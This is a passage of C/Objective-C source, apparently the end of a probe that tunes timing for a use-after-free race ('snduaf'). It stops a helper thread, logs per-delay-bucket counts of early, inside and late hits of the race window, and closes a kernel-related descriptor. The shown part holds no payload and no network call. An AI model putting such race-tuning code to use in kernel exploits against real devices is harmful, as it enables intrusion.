                tn - t_start, rounds, token_fail, recv_fail, badpkt, send_err, close_err,
                early, inside, late,
                cb_all[0], cb_all[1], cb_all[2], cb_all[3], cb_all[4]];
        }
    }

    atomic_store(&g_closer_stop, 1);
    // wake closer if it is spinning on req
    atomic_fetch_add(&g_closer_req, 1);
    pthread_join(cth, NULL);

    [[ProbeLog shared] log:@"snduaf: done rounds=%llu tfail=%llu rfail=%llu serr=%llu cerr=%llu early=%llu inside=%llu late=%llu stuck=%llu",
        rounds, token_fail, recv_fail, send_err, close_err, early, inside, late, stuck];
    for (int i = 0; i < SND_NBUCKET; i++) {
        struct snd_bstat *st = &bs[i];
        if (!st->n) continue;
        [[ProbeLog shared] log:@"snduaf: bucket %d delay~%d-%dus n=%llu early=%llu inside=%llu late=%llu serr=%llu cerr=%llu close_us <10:%llu 10-30:%llu 30-100:%llu 100-300:%llu >=300:%llu avg_send=%.1f avg_close=%.1f",
            i, i * 20, (i + 1) * 20, st->n, st->early, st->inside, st->late, st->send_err, st->close_err,
            st->cb[0], st->cb[1], st->cb[2], st->cb[3], st->cb[4],
            st->n ? (double)st->sum_send_us / (double)st->n : 0.0,
            st->n ? (double)st->sum_close_us / (double)st->n : 0.0];
    }

    snd_write_last(@"snduaf: done");
    close(kfd);
    [[ProbeLog shared] log:@"snduaf: end"];
}
